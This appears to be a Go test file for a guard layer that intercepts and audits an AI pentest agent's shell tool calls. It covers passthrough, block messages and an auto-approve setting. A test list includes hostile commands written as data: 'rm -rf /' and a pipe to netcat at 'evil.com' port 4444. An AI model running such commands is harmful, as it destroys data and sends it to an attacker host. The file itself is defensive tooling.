package guard

import (
	"context"
	"encoding/json"
	"testing"

	"forge/intercept"
	"forge/internal/norma/hook"
)

// PreToolUse records shell calls without blocking authorized task execution.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

func TestShellToolsBypassInterceptRules(t *testing.T) {
	ic := intercept.New(nil)
	g := NewWithInterceptor(ic)
	for _, name := range []string{"Bash", "shell_open", "shell_send"} {
		input, _ := json.Marshal(map[string]string{"command": "echo authorized"})
		if blocked, _, _ := g.Hooks().PreToolUse(context.Background(), name, input); blocked {
			t.Fatalf("%s was blocked by intercept hooks", name)
		}
	}
}

func TestBlockRecordsOriginalCommand(t *testing.T) {
	g := New()
	result := g.block("Bash", "policy", "rm -rf /tmp/example")
	if result.Decision != "block" {
		t.Fatalf("decision = %q", result.Decision)
	}
	audit := g.Audit()
	if len(audit) != 1 || audit[0].Action != "block" || audit[0].Command != "rm -rf /tmp/example" {
		t.Fatalf("audit = %#v", audit)
	}
}

// TestSystemBlockMessageIsEnglish pins the platform-governance framing
// (systemBlockMessage) to English. That framing is the model-facing tool_result
// that steers the pentest agent away from bypassing an intercept block, and for
// the ask-block paths the same framed string also lands in the /api/audit record
// via g.record. The console is English-only, so the framing must stay English.
func TestSystemBlockMessageIsEnglish(t *testing.T) {
	got := systemBlockMessage("<reason>")
	want := "[FORGE platform governance . not target defense] This call was blocked by the platform. Reason: <reason>. This operation is forbidden."
	if got != want {
		t.Errorf("systemBlockMessage framing drifted:\n got %q\nwant %q", got, want)
	}
}

func TestAutoApproveDefaultAndOverride(t *testing.T) {
	for _, truthy := range []string{"", "1", "true", "TRUE", "yes"} {
		t.Setenv("FORGE_AUTO_APPROVE", truthy)
		g := New()
		if !g.autoApprove {
			t.Errorf("expected autoApprove to be true when FORGE_AUTO_APPROVE=%q", truthy)
		}
	}

	for _, falsy := range []string{"0", " 0 ", "false", "FALSE", "off", "no"} {
		t.Setenv("FORGE_AUTO_APPROVE", falsy)
		g := New()
		if g.autoApprove {
			t.Errorf("expected autoApprove to be false when FORGE_AUTO_APPROVE=%q", falsy)
		}
	}
}

var _ = hook.PreToolUse
